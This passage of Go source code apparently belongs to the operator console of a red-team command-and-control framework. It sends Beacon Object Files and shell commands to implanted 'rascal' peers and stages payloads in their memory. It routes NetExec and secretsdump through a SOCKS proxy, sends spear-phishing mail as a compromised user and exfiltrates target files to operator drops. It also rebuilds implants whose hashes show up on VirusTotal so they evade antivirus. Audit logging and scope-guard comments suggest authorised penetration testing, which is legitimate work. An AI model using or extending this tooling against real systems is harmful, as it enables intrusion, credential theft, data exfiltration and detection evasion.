					fmt.Println(tui.Err("armory exec packs args after \"--\"; no token may precede it (entry comes from the armory index)"))
					return
				}
				if entry.Format == armory.FormatPE {
					fmt.Println(tui.Err("the -- packer builds a BeaconData blob (COFF/object BOFs); a BOF-PE takes a base64 command line — pass it positionally"))
					return
				}
				blob, perr := packBeaconArgs(extra[sep+1:])
				if perr != nil {
					fmt.Println(tui.Err("BOF args: " + perr.Error()))
					return
				}
				bofPayload += " " + blob
			} else if len(extra) >= 1 {
				bofPayload += " " + extra[0]
			}

			sigNote := tui.Gray + "unsigned" + tui.Reset
			if signed {
				sigNote = tui.Green + "signed" + tui.Reset
			}
			fmt.Printf("  %s⟳%s Sending %s %s(%d bytes, %s)%s [%s]%s to %s...\n",
				tui.Yellow, tui.Reset, bofName, tui.Gray, len(data), entry.Source, tui.Reset, sigNote, kindNote, tui.Peer(peer))
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "armory exec "+bofName,
					fmt.Sprintf("source=%s size=%d sha256=%s", entry.Source, len(data), armory.ComputeSHA256(data)))
			}

			cmdID, err := client.Send("send", peer, bofPayload)
			if err != nil {
				fmt.Println(tui.Err("Sending BOF: " + err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] BOF sent. Output will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}

		case "push":
			// P.9.3: transfer a (optionally signed) BOF to the peer's in-memory
			// cache WITHOUT executing it — deferred execution. Returns the cache
			// id to run later with `armory run <id>`. Avoids re-transfer on each
			// run (Module S transfer-once) and lets the operator stage before act.
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory push <name>   (preload on peer, no exec; run later with 'armory run <id>')"))
				return
			}
			mu.RLock()
			peer := selectedPeer
			mu.RUnlock()
			if peer == "" {
				fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
				return
			}
			bofName := args[1]
			data, entry, err := armoryIndex.Fetch(bofName)
			if err != nil {
				fmt.Println(tui.Err("Fetch BOF: " + err.Error()))
				return
			}
			sendData, signed := maybeSignBOF(data)
			b64Data := base64.StdEncoding.EncodeToString(sendData)

			sigNote := tui.Gray + "unsigned" + tui.Reset
			if signed {
				sigNote = tui.Green + "signed" + tui.Reset
			}
			fmt.Printf("  %s⟳%s Preloading %s %s(%d bytes, %s)%s [%s] on %s (no exec)...\n",
				tui.Yellow, tui.Reset, bofName, tui.Gray, len(data), entry.Source, tui.Reset, sigNote, tui.Peer(peer))
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "armory push "+bofName,
					fmt.Sprintf("source=%s size=%d signed=%v sha256=%s", entry.Source, len(data), signed, armory.ComputeSHA256(data)))
			}

			cmdID, err := client.Send("send", peer, "bof-preload "+b64Data)
			if err != nil {
				fmt.Println(tui.Err("Preloading BOF: " + err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] Preload sent. Cache id will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println("  " + resp)
				fmt.Printf("  %sRun it with %sarmory run <id>%s (or bof-run <id>)%s\n",
					tui.Gray, tui.Cyan, tui.Gray, tui.Reset)
				// Record the transfer against the peer using the cache id the rascal
				// confirmed, so `cache` can report it. Only confirmed pushes are
				// ledgered — on timeout the id arrives async and is not captured.
				if id := parseCacheID(resp); id != "" {
					xferLedger.Record(xfer.Event{
						Peer: peer, Name: bofName, CacheID: id, Source: string(entry.Source),
						Size: len(data), Signed: signed, Kind: xfer.Cached,
					})
				}
			}

		case "run":
			// P.9.3: execute a previously pushed BOF from the peer's cache by id,
			// with no re-transfer.
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory run <cache-id> [entry_func] [base64_args] | -- <typed args…>  (z:str i:int s:short b64: file:; bare=string)"))
				return
			}
			mu.RLock()
			peer := selectedPeer
			mu.RUnlock()
			if peer == "" {
				fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
				return
			}
			// `armory run <id> [entry] -- <typed args…>` packs the BeaconData blob
			// (bofpack.go), same grammar as `bof`. Without `--`, the legacy positional
			// form (pre-packed base64 token) is forwarded unchanged. A cached BOF-PE
			// takes a base64 command line — pass it positionally, not via `--`.
			runPayload := "bof-run " + args[1]
			runEntry, runRawArgs, runPacked, runPerr := splitEntryAndPackArgs(args[2:], "go")
			if runPerr != nil {
				fmt.Println(tui.Err("BOF args: " + runPerr.Error()))
				return
			}
			if runPacked {
				runPayload += " " + runEntry + " " + runRawArgs
			} else if len(args) > 2 {
				runPayload += " " + strings.Join(args[2:], " ")
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, "armory run "+args[1], "")
			}
			cmdID, err := client.Send("send", peer, runPayload)
			if err != nil {
				fmt.Println(tui.Err("Running BOF: " + err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] Run sent. Output will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}

		case "install":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory install <name>"))
				return
			}
			bofName := args[1]
			fmt.Printf("  %s⟳%s Installing %s%s%s from remote armory...\n",
				tui.Yellow, tui.Reset, tui.Cyan, bofName, tui.Reset)
			entry, size, err := armoryIndex.Install(bofName)
			if err != nil {
				fmt.Println(tui.Err(err.Error()))
				return
			}
			fmt.Println(tui.Ok(fmt.Sprintf("Installed %s (%d bytes, %s/%s, sha256=%s)",
				entry.Name, size, entry.OS, entry.Arch, armory.ComputeSHA256(make([]byte, 0)))))
			// Refresh index so cached status is updated
			armoryIndex.Refresh()

		case "sources":
			if armoryConfig == nil {
				fmt.Println("  No armory config loaded")
				return
			}
			sources := armoryConfig.Sources
			if len(sources) == 0 {
				fmt.Println("  No armory sources configured")
				fmt.Printf("  %sUse %sarmory add <name> <url>%s to add one%s\n",
					tui.Gray, tui.Cyan, tui.Gray, tui.Reset)
				return
			}
			fmt.Printf("\n  %s%-16s %-8s %-8s %s%s\n",
				tui.Gray, "NAME", "ENABLED", "FORMAT", "URL", tui.Reset)
			for _, s := range sources {
				enabled := tui.Green + "yes" + tui.Reset
				if !s.Enabled {
					enabled = tui.Red + "no " + tui.Reset
				}
				format := s.Format
				if format == "" {
					format = "auto"
				}
				auth := ""
				if s.Authorization != "" {
					auth = " " + tui.Gray + "[auth]" + tui.Reset
				}
				url := s.RepoURL
				if len(url) > 60 {
					url = url[:57] + "..."
				}
				fmt.Printf("  %-16s %s    %-8s %s%s\n", s.Name, enabled, format, url, auth)
			}
			fmt.Println()

		case "add":
			if len(args) < 3 {
				fmt.Println(tui.Err("Usage: armory add <name> <url> [--format sliver|raccoons] [--auth <token>]"))
				return
			}
			name := args[1]
			url := args[2]
			format := ""
			auth := ""
			for i := 3; i < len(args)-1; i++ {
				switch args[i] {
				case "--format":
					format = args[i+1]
					i++
				case "--auth":
					auth = args[i+1]
					i++
				}
			}
			if armoryConfig == nil {
				fmt.Println(tui.Err("No armory config available"))
				return
			}
			armoryConfig.Add(armory.ArmorySourceConfig{
				Name:          name,
				RepoURL:       url,
				Authorization: auth,
				Enabled:       true,
				Format:        format,
			})
			if err := armoryConfig.Save(); err != nil {
				fmt.Println(tui.Err("Save config: " + err.Error()))
				return
			}
			// Add provider and refresh
			homeDir, _ := os.UserHomeDir()
			if homeDir != "" {
				cacheDir := filepath.Join(homeDir, ".raccoons", "armory", "remote")
				src, _ := armoryConfig.Get(name)
				armoryIndex.AddProvider(armory.NewRemoteProvider(src, cacheDir))
			}
			fmt.Println(tui.Ok("Added armory source: " + name))
			fmt.Printf("  %sRun %sarmory refresh%s to fetch the index%s\n",
				tui.Gray, tui.Cyan, tui.Gray, tui.Reset)

		case "remove":
			if len(args) < 2 {
				fmt.Println(tui.Err("Usage: armory remove <name>"))
				return
			}
			name := args[1]
			if armoryConfig == nil {
				fmt.Println(tui.Err("No armory config available"))
				return
			}
			if !armoryConfig.Remove(name) {
				fmt.Printf("  Armory source %q not found\n", name)
				return
			}
			if err := armoryConfig.Save(); err != nil {
				fmt.Println(tui.Err("Save config: " + err.Error()))
				return
			}
			fmt.Println(tui.Ok("Removed armory source: " + name))
			fmt.Printf("  %sRun %sarmory refresh%s to update the index%s\n",
				tui.Gray, tui.Cyan, tui.Gray, tui.Reset)

		case "serve":
			// Module P.9.1: run the Private Armory Server on the controller host.
			// Loopback-only; never internet-facing, never on the target.
			if len(args) >= 2 && args[1] == "stop" {
				if privateArmorySrv == nil {
					fmt.Println("  Private Armory Server is not running")
					return
				}
				privateArmorySrv.Stop()
				privateArmorySrv = nil
				fmt.Println(tui.Ok("Private Armory Server stopped"))
				return
			}
			if privateArmory == nil {
				fmt.Println(tui.Err("No private armory available (could not resolve ~/.raccoons/armory)"))
				fmt.Printf("  %sInitialise one with %skitgen armory init%s\n", tui.Gray, tui.Cyan, tui.Reset)
				return
			}
			if privateArmorySrv != nil {
				fmt.Println("  Private Armory Server is already running")
				fmt.Printf("  %sUse %sarmory serve stop%s to stop it first%s\n", tui.Gray, tui.Cyan, tui.Gray, tui.Reset)
				return
			}
			listen := "127.0.0.1:9090"
			if len(args) >= 2 && args[1] != "" {
				listen = args[1]
			}
			srv := armory.NewServer(privateArmory, listen)
			addr, err := srv.Start()
			if err != nil {
				fmt.Println(tui.Err("Start server: " + err.Error()))
				return
			}
			privateArmorySrv = srv
			fmt.Println(tui.Ok(fmt.Sprintf("Private Armory Server on http://%s serving %d BOF(s)", addr, privateArmory.Count())))
			fmt.Printf("  %sindex: /api/v1/index  ·  loopback only  ·  %sarmory serve stop%s to stop%s\n",
				tui.Gray, tui.Cyan, tui.Gray, tui.Reset)

		default:
			fmt.Println(tui.Err("Unknown armory subcommand: " + args[0]))
		}

	case "proxy-env":
		port := "1080"
		if len(args) > 0 {
			port = args[0]
		}
		fmt.Printf("  %sCopy/paste to configure tools:%s\n\n", tui.Gray, tui.Reset)
		fmt.Printf("  export ALL_PROXY=socks5h://127.0.0.1:%s\n", port)
		fmt.Printf("  export HTTP_PROXY=socks5h://127.0.0.1:%s\n", port)
		fmt.Printf("  export HTTPS_PROXY=socks5h://127.0.0.1:%s\n", port)
		fmt.Printf("  export NO_PROXY=127.0.0.1,localhost\n\n")
		if runtime.GOOS == "windows" {
			fmt.Printf("  %s# PowerShell equivalent:%s\n", tui.Gray, tui.Reset)
			fmt.Printf("  $env:ALL_PROXY=\"socks5h://127.0.0.1:%s\"\n", port)
			fmt.Printf("  $env:HTTPS_PROXY=\"socks5h://127.0.0.1:%s\"\n\n", port)
		}

	case "proxy-config":
		port := "1080"
		if len(args) > 0 {
			port = args[0]
		}
		fmt.Printf("  %sproxychains config (~/.proxychains/proxychains.conf):%s\n\n", tui.Gray, tui.Reset)
		fmt.Printf("  [ProxyList]\n")
		fmt.Printf("  socks5  127.0.0.1  %s\n\n", port)
		fmt.Printf("  %s# gopacket/impacket-go native:%s\n", tui.Gray, tui.Reset)
		fmt.Printf("  <tool> -proxy socks5h://127.0.0.1:%s\n\n", port)
		fmt.Printf("  %s# NetExec via proxychains:%s\n", tui.Gray, tui.Reset)
		fmt.Printf("  proxychains -q nxc smb <target> -u <user> -p <pass>\n\n")

	case "krb5-config":
		if len(args) < 2 {
			fmt.Printf("  %sUsage:%s krb5-config <REALM> <KDC_IP>\n\n", tui.Yellow, tui.Reset)
			fmt.Println("  Generates /etc/krb5.conf for Kerberos through SOCKS5")
			return
		}
		realm := strings.ToUpper(args[0])
		kdc := args[1]
		port := "88"
		if len(args) > 2 {
			port = args[2]
		}
		fmt.Printf("  %s# /etc/krb5.conf%s\n", tui.Gray, tui.Reset)
		fmt.Printf("  [libdefaults]\n")
		fmt.Printf("      default_realm = %s\n", realm)
		fmt.Printf("      dns_lookup_realm = false\n")
		fmt.Printf("      dns_lookup_kdc = false\n\n")
		fmt.Printf("  [realms]\n")
		fmt.Printf("      %s = {\n", realm)
		fmt.Printf("          kdc = %s:%s\n", kdc, port)
		fmt.Printf("          admin_server = %s:%s\n", kdc, port)
		fmt.Printf("      }\n\n")
		fmt.Printf("  [domain_realm]\n")
		fmt.Printf("      .%s = %s\n", strings.ToLower(realm), realm)
		fmt.Printf("      %s = %s\n\n", strings.ToLower(realm), realm)

	case "busybof":
		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer == "" {
			fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
			return
		}
		busybofPayload := "busybof"
		if len(args) > 0 {
			busybofPayload += " " + strings.Join(args, " ")
		}
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, busybofPayload, "")
		}
		cmdID, err := client.Send("send", peer, busybofPayload)
		if err != nil {
			fmt.Println(tui.Err("Sending busybof: " + err.Error()))
			return
		}
		if cmdID == "" {
			return
		}
		resp, err := client.WaitAsync(cmdID, 30*time.Second)
		if err != nil {
			if err.Error() == "timeout" {
				fmt.Printf("[cmd:%s] BusyBOF sent. Output will appear asynchronously.\n", cmdID)
			} else {
				fmt.Println(tui.Err(err.Error()))
			}
			return
		}
		if resp != "" {
			fmt.Println(resp)
		}

	case "nxc", "netexec":
		// NetExec via the mesh SOCKS5 proxy (operator-host process, not the target).
		runExternal("nxc", args)

	case "crackmapexec", "cme":
		runExternal("crackmapexec", args)

	case "gopacket", "gp":
		// `gopacket secretsdump …` → runs the `gopacket-secretsdump` binary with a
		// -proxy flag auto-injected. Maps the subtool name to its binary.
		if len(args) == 0 {
			fmt.Printf("  %sUsage:%s gopacket <tool> [args...]\n", tui.Yellow, tui.Reset)
			fmt.Println("    gopacket secretsdump 'corp/admin:pass@dc01'")
			fmt.Println("    gopacket getuserspns 'corp/user:pass@dc01'")
			fmt.Println("    gopacket smbclient  'corp/admin:pass@fs01'")
			return
		}
		runExternal("gopacket-"+args[0], args[1:])

	case "crackcoon", "tdc":
		// Crackcoon: submit a payload to the Transportable Detonation Chamber,
		// detonate it, and pretty-print the verdict. Operator-local (lab host),
		// not a mesh/peer command — see controller/crackcoon.go.
		runCrackcoon(args)

	case "audit":
		// Query the active engagement's encrypted audit table (store-backed).
		runAuditCommand(args)

	case "spearphish":
		// Internal spear-phishing: send one targeted mail through the target's own
		// SMTP relay as the compromised user (pkg/mail; scope-guarded, P5).
		runSpearphishCommand(args)

	case "outlook-send", "outlook":
		// Internal spear-phishing via the Outlook COM object model: send as the
		// logged-on user through their own Outlook profile (Sent Items + signature,
		// no SMTP relay). Windows-x64 BOF; scope-guarded, P5.
		runOutlookSendCommand(args)

	case "exfil":
		// Out-of-band file exfiltration: the rascal reads a file ON THE TARGET and
		// PUTs it (PSK-sealed by default) to an operator drop — an egress drop-sink
		// (T1041) or a presigned cloud-bucket URL (T1567.002). Mesh-independent.
		runExfilCommand(args)

	case "finding", "findings":
		// Harvested-credential findings + scanner import (store-backed).
		runFindingCommand(args)

	case "plan":
		// Engagement planning: client/contacts, phase timeline, scope (store-backed).
		runPlanCommand(args)

	case "client":
		// Client organisation + points of contact (store-backed).
		runClientCommand(args)

	case "report-finding", "rf":
		// Structured, operator-authored report writeups (store-backed).
		runReportFindingCommand(args)

	case "migrate":
		// One-shot import of legacy JSON/JSONL artifacts into the store.
		runMigrateCommand(args)

	default:
		// Auto-dispatch bf-* commands as busybof
		if strings.HasPrefix(cmd, "bf-") {
			mu.RLock()
			peer := selectedPeer
			mu.RUnlock()
			if peer == "" {
				fmt.Println(tui.Warn("No peer selected. Use " + tui.Cmd("use <peerID>") + tui.Yellow + " first"))
				return
			}
			busybofPayload := "busybof " + cmd
			if len(args) > 0 {
				busybofPayload += " " + strings.Join(args, " ")
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, busybofPayload, "")
			}
			cmdID, err := client.Send("send", peer, busybofPayload)
			if err != nil {
				fmt.Println(tui.Err("Sending busybof: " + err.Error()))
				return
			}
			if cmdID == "" {
				return
			}
			resp, err := client.WaitAsync(cmdID, 30*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("[cmd:%s] BusyBOF sent. Output will appear asynchronously.\n", cmdID)
				} else {
					fmt.Println(tui.Err(err.Error()))
				}
				return
			}
			if resp != "" {
				fmt.Println(resp)
			}
			return
		}

		mu.RLock()
		peer := selectedPeer
		mu.RUnlock()

		if peer != "" {
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, peer, input, "")
			}
			// Send the command and get the unique CmdID
			cmdID, err := client.Send("send", peer, input)
			if err != nil {
				fmt.Println(tui.Err("Sending command: " + err.Error()))
				return
			}

			if cmdID == "" {
				return
			}

			// Wait for the response with a timeout
			// Most commands are fast (ls, pwd, etc.), so 10s is plenty.
			resp, err := client.WaitAsync(cmdID, 10*time.Second)
			if err != nil {
				if err.Error() == "timeout" {
					fmt.Printf("  %s[%s]%s Command sent. Output will appear asynchronously.\n", tui.Gray, cmdID, tui.Reset)
				} else {
					fmt.Println(tui.Err("Waiting for response: " + err.Error()))
				}
				return
			}

			if resp != "" {
				fmt.Println(colorizePeerOutput(input, resp))
				if auditLog != nil {
					detail := resp
					if len(detail) > 512 {
						detail = detail[:512] + "..."
					}
					auditLog.Log(audit.EventCommandResult, peer, input, detail)
				}
			}
		} else {
			fmt.Printf("  %s?%s Unknown command: %s%s%s %s(type 'help')%s\n", tui.Red, tui.Reset, tui.BrightWhite, cmd, tui.Reset, tui.Gray, tui.Reset)
		}
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// BlueCheck — REPL surface for the rascal SHA-256 / VirusTotal burn monitor.
// Mirrors the web console's /api/bluecheck* endpoints. Lookup-only: BlueCheck
// never uploads a sample; a hash appearing in VirusTotal means it reached AV
// vendors (BURNED). VT lookups require the VT_API_KEY env var.
// ─────────────────────────────────────────────────────────────────────────────

func runBlueCheck(args []string) {
	if blueCheck == nil {
		fmt.Println(tui.Err("BlueCheck is unavailable (controller has no writable home dir)."))
		return
	}
	sub := ""
	if len(args) > 0 {
		sub = strings.ToLower(args[0])
	}
	switch sub {
	case "", "status":
		printBlueCheckStatus(blueCheck.Status())
	case "check":
		fmt.Println(tui.Info("BlueCheck: running VirusTotal lookups…"))
		ctx, cancel := context.WithTimeout(context.Background(), 90*time.Second)
		defer cancel()
		printBlueCheckStatus(blueCheck.CheckNow(ctx))
	case "enable", "on":
		cfg := blueCheck.Config()
		cfg.Enabled = true
		applyBlueCheckConfig(cfg, "periodic checks enabled")
	case "disable", "off":
		cfg := blueCheck.Config()
		cfg.Enabled = false
		applyBlueCheckConfig(cfg, "periodic checks disabled")
	case "watch":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck watch <dir>"))
			return
		}
		dir := strings.Join(args[1:], " ")
		cfg := blueCheck.Config()
		cfg.WatchedDirs = append(cfg.WatchedDirs, dir)
		applyBlueCheckConfig(cfg, "watching "+dir)
	case "unwatch":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck unwatch <dir>"))
			return
		}
		dir := strings.Join(args[1:], " ")
		cfg := blueCheck.Config()
		kept := cfg.WatchedDirs[:0]
		removed := false
		for _, d := range cfg.WatchedDirs {
			if d == dir {
				removed = true
				continue
			}
			kept = append(kept, d)
		}
		cfg.WatchedDirs = kept
		if !removed {
			fmt.Println(tui.Warn("Not a watched folder: " + dir))
			return
		}
		applyBlueCheckConfig(cfg, "stopped watching "+dir)
	case "add":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck add <sha256> [label]"))
			return
		}
		hash := strings.ToLower(args[1])
		if !isSHA256Hex(hash) {
			fmt.Println(tui.Warn("That does not look like a SHA-256 hex digest (64 hex chars); it will be dropped on save."))
		}
		label := strings.Join(args[2:], " ")
		cfg := blueCheck.Config()
		cfg.ManualHashes = append(cfg.ManualHashes, bluecheck.Artifact{Hash: hash, Label: label})
		applyBlueCheckConfig(cfg, "added manual hash "+shortHash(hash))
	case "rm", "remove":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck rm <sha256>"))
			return
		}
		want := strings.ToLower(args[1])
		cfg := blueCheck.Config()
		kept := cfg.ManualHashes[:0]
		removed := false
		for _, a := range cfg.ManualHashes {
			if a.Hash == want || strings.HasPrefix(a.Hash, want) {
				removed = true
				continue
			}
			kept = append(kept, a)
		}
		cfg.ManualHashes = kept
		if !removed {
			fmt.Println(tui.Warn("No manual hash matching: " + want))
			return
		}
		applyBlueCheckConfig(cfg, "removed manual hash "+shortHash(want))
	case "interval":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck interval <minutes>  (0 = manual-only)"))
			return
		}
		n, err := strconv.Atoi(args[1])
		if err != nil || n < 0 {
			fmt.Println(tui.Err("interval must be a non-negative integer (minutes)"))
			return
		}
		cfg := blueCheck.Config()
		cfg.IntervalMinutes = n
		msg := fmt.Sprintf("interval set to %d min", n)
		if n == 0 {
			msg = "interval set to manual-only"
		}
		applyBlueCheckConfig(cfg, msg)
	case "tier":
		if len(args) < 2 || (strings.ToLower(args[1]) != "free" && strings.ToLower(args[1]) != "pro") {
			fmt.Println(tui.Err("Usage: bluecheck tier <free|pro>"))
			return
		}
		cfg := blueCheck.Config()
		cfg.Tier = strings.ToLower(args[1])
		cfg.RatePerMin = 0 // let normalize() apply the tier default
		cfg.DailyCap = 0
		applyBlueCheckConfig(cfg, "tier set to "+cfg.Tier)
	case "webhook", "webhooks":
		runBlueCheckWebhook(args[1:])
	case "on-burn", "onburn", "action":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck on-burn <notify|rebuild|morph>"))
			return
		}
		act := bluecheck.NormalizeAction(args[1])
		cfg := blueCheck.Config()
		cfg.OnBurn = string(act)
		msg := "on-burn action set to " + string(act)
		if act != bluecheck.OnBurnNotify {
			msg += " (opt-in auto-repair; needs `rebuild-config` + MORPH_SIGN_KEY for push — else falls back to notify)"
		}
		applyBlueCheckConfig(cfg, msg)
	case "rebuild-config", "spec":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck rebuild-config <path-to-spec.json>"))
			return
		}
		path := strings.Join(args[1:], " ")
		if _, err := loadRebuildSpec(path); err != nil {
			fmt.Println(tui.Warn("spec not valid yet (" + err.Error() + ") — saved anyway; fix before a burn fires"))
		}
		cfg := blueCheck.Config()
		cfg.RebuildConfig = path
		applyBlueCheckConfig(cfg, "rebuild spec set to "+path)
	case "inventory", "inv":
		fmt.Println(tui.Info("BlueCheck: refreshing peer→hash inventory (sending `info` to peers)…"))
		ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
		defer cancel()
		n, err := refreshBlueCheckInventory(ctx)
		if err != nil {
			fmt.Println(tui.Warn("inventory refresh interrupted: " + err.Error()))
		}
		printBlueCheckInventory(n)
	case "rebuild":
		runBlueCheckRebuild(args[1:])
	case "morph":
		runBlueCheckMorph(args[1:])
	case "history", "log":
		runBlueCheckHistory()
	default:
		printBlueCheckUsage()
	}
}

func runBlueCheckWebhook(args []string) {
	sub := ""
	if len(args) > 0 {
		sub = strings.ToLower(args[0])
	}
	switch sub {
	case "", "list":
		st := blueCheck.Status()
		if len(st.Webhooks) == 0 {
			fmt.Println("  No webhooks configured. Add one: bluecheck webhook add <slack|discord|teams> <url>")
			return
		}
		fmt.Printf("  %s%-3s %-8s %s%s\n", tui.Gray, "#", "TYPE", "URL (masked)", tui.Reset)
		for i, w := range st.Webhooks {
			fmt.Printf("  %-3d %-8s %s\n", i+1, w.Type, w.URL)
		}
	case "add":
		if len(args) < 3 {
			fmt.Println(tui.Err("Usage: bluecheck webhook add <slack|discord|teams> <url>"))
			return
		}
		t := strings.ToLower(args[1])
		switch t {
		case "slack", "discord", "teams":
		default:
			fmt.Println(tui.Err("webhook type must be slack, discord or teams"))
			return
		}
		url := strings.Join(args[2:], " ")
		cfg := blueCheck.Config()
		cfg.Webhooks = append(cfg.Webhooks, bluecheck.Webhook{Type: t, URL: url})
		applyBlueCheckConfig(cfg, "added "+t+" webhook")
	case "rm", "remove":
		if len(args) < 2 {
			fmt.Println(tui.Err("Usage: bluecheck webhook rm <index>  (see 'bluecheck webhook list')"))
			return
		}
		idx, err := strconv.Atoi(args[1])
		cfg := blueCheck.Config()
		if err != nil || idx < 1 || idx > len(cfg.Webhooks) {
			fmt.Println(tui.Err(fmt.Sprintf("index must be 1..%d", len(cfg.Webhooks))))
			return
		}
		removed := cfg.Webhooks[idx-1]
		cfg.Webhooks = append(cfg.Webhooks[:idx-1], cfg.Webhooks[idx:]...)
		applyBlueCheckConfig(cfg, "removed "+removed.Type+" webhook")
	case "test":
		fmt.Println(tui.Info("BlueCheck: sending test notifications…"))
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		results := blueCheck.TestWebhooks(ctx)
		if len(results) == 0 {
			fmt.Println("  No webhooks configured.")
			return
		}
		for _, r := range results {
			if strings.Contains(r, "ERROR") {
				fmt.Println("  " + tui.Err(r))
			} else {
				fmt.Println("  " + tui.Ok(r))
			}
		}
	default:
		fmt.Println(tui.Err("Usage: bluecheck webhook <list|add|rm|test>"))
	}
}

// printBlueCheckInventory renders the peer→binary-hash inventory (populated by
// `bluecheck inventory`). n is how many peers reported a hash this refresh.
func printBlueCheckInventory(n int) {
	peerHashMu.RLock()
	inv := make(map[string]string, len(peerBinaryHashes))
	for k, v := range peerBinaryHashes {
		inv[k] = v
	}
	peerHashMu.RUnlock()

	fmt.Printf("  %sPeer→binary inventory%s (%d captured this refresh, %d known)\n",
		tui.Bold+tui.Cyan, tui.Reset, n, len(inv))
	if len(inv) == 0 {
		fmt.Println("  No peer hashes yet. Peers must run a rascal new enough to emit the SelfSHA256 line in `info`.")
		return
	}
	// Cross-reference against tracked-burned hashes so the operator can see which
	// peers are running a burned build right now.
	burned := map[string]bool{}
	for _, a := range blueCheck.Status().Artifacts {
		if a.Status == "burned" {
			burned[a.Hash] = true
		}
	}
	peers := make([]string, 0, len(inv))
	for p := range inv {
		peers = append(peers, p)
	}
	sort.Strings(peers)
	fmt.Printf("  %s%-22s %-18s %s%s\n", tui.Gray, "PEER", "BINARY SHA-256", "STATE", tui.Reset)
	for _, p := range peers {
		state := tui.Gray + "unknown" + tui.Reset
		if burned[inv[p]] {
			state = tui.Red + "BURNED" + tui.Reset
		}
		short := p
		if len(short) > 22 {
			short = short[:19] + "…"
		}
		fmt.Printf("  %-22s %-18s %s\n", short, shortHash(inv[p]), state)
	}
}

// runBlueCheckRebuild forces a local rebuild (no push) from the configured (or
// an explicitly given) rebuild spec. Useful to validate the spec / refresh the
// tracked variant without waiting for a burn.
func runBlueCheckRebuild(args []string) {
	specPath, spec, kitgenBin, ok := resolveRebuildInputs(args)
	if !ok {
		return
	}
	fmt.Printf("  %s⟳%s BlueCheck: rebuilding %s/%s via %s (%s)…\n",
		tui.Yellow, tui.Reset, spec.OS, spec.Arch, filepath.Base(kitgenBin), specPath)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()
	path, hash, err := rebuildVariant(ctx, spec, kitgenBin)
	if err != nil {
		fmt.Println(tui.Err("rebuild failed: " + err.Error()))
		return
	}
	trackNewVariant(hash, "manual rebuild")
	fmt.Println(tui.Ok(fmt.Sprintf("rebuilt %s (sha256 %s) — now tracked. Push with: morph-sign + morph, or `bluecheck morph <burned-hash>`.", path, hash)))
}

// runBlueCheckMorph runs the full repair for peers running a given burned hash:
// rebuild + sign + morph-push. Fail-closed — requires a rebuild spec, kitgen,
// MORPH_SIGN_KEY, and at least one matched peer.
func runBlueCheckMorph(args []string) {
	if len(args) < 1 || !isSHA256Hex(strings.ToLower(args[0])) {
		fmt.Println(tui.Err("Usage: bluecheck morph <sha256-of-burned-build>   (see `bluecheck inventory`)"))
		return
	}
	hash := strings.ToLower(args[0])
	specPath, spec, kitgenBin, ok := resolveRebuildInputs(args[1:])
	if !ok {
		return
	}
	signKey := strings.TrimSpace(os.Getenv(EnvMorphKey))
	if signKey == "" {
		fmt.Println(tui.Err("MORPH_SIGN_KEY unset — cannot sign/push (fail-closed). Export it in the environment (never on argv)."))
		return
	}
	peers := findPeersWithHash(hash)
	if len(peers) == 0 {
		fmt.Println(tui.Warn("No peers matched " + shortHash(hash) + " — run `bluecheck inventory` first. Aborting (nothing to push to)."))
		return
	}
	fmt.Printf("  %s⟳%s BlueCheck: rebuild+sign+morph → %d peer(s) running %s (%s)…\n",
		tui.Yellow, tui.Reset, len(peers), shortHash(hash), specPath)
	ev := bluecheck.BurnEvent{Hash: hash, Action: bluecheck.OnBurnMorph, Config: blueCheck.Config()}
	runAutoRepair(context.Background(), ev, spec, kitgenBin, signKey)
	fmt.Println(tui.Ok("Auto-repair finished — per-peer results in `bluecheck history` / the audit log."))
}

// resolveRebuildInputs loads the rebuild spec (from an explicit path arg or the
// configured one) and resolves kitgen, printing a clear error and returning
// ok=false when any input is missing.
func resolveRebuildInputs(args []string) (specPath string, spec rebuildSpec, kitgenBin string, ok bool) {
	specPath = strings.TrimSpace(blueCheck.Config().RebuildConfig)
	if len(args) > 0 {
		specPath = strings.Join(args, " ")
	}
	if specPath == "" {
